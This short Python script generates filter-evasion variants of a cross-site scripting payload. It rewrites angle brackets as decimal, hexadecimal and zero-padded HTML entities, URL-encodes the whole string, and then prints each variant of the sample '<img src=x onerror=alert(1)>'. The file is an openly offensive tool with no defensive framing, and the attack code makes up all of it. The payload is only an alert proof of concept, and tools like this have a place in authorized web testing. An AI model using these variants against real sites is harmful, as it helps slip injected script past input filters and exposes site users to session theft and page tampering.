import urllib.parse

def encode_angle_brackets_numeric(payload: str) -> str:
    """Replace < and > with decimal HTML entities like &#60; and &#62;."""
    return payload.replace("<", "&#60;").replace(">", "&#62;")

def encode_angle_brackets_hex(payload: str) -> str:
    """Replace < and > with hex HTML entities like &#x3C; and &#x3E;."""
    return payload.replace("<", "&#x3C;").replace(">", "&#x3E;")

def encode_angle_brackets_zero_padded(payload: str) -> str:
    """Replace < and > with zero-padded decimal entities like &#000000060; and &#000000062;."""
    return payload.replace("<", "&#000000060;").replace(">", "&#000000062;")

def url_encode_payload(payload: str) -> str:
    """URL-encode the entire payload, turning special characters into %XX sequences."""
    return urllib.parse.quote(payload)

def generate_xss_variants(base_payload: str):
    """
    Generate several encoded/obfuscated variants of a base XSS payload.
    Returns a dict: {variant_name: payload_string}.
    """
    variants = {}
    variants["original"] = base_payload
    variants["numeric_entities"] = encode_angle_brackets_numeric(base_payload)
    variants["hex_entities"] = encode_angle_brackets_hex(base_payload)
    variants["zero_padded_entities"] = encode_angle_brackets_zero_padded(base_payload)
    variants["url_encoded"] = url_encode_payload(base_payload)
    return variants

if __name__ == "__main__":
    base_payload = "<img src=x onerror=alert(1)>"
    variants = generate_xss_variants(base_payload)
    for name, payload in variants.items():
        print(f"\n[{name}]\n{payload}")
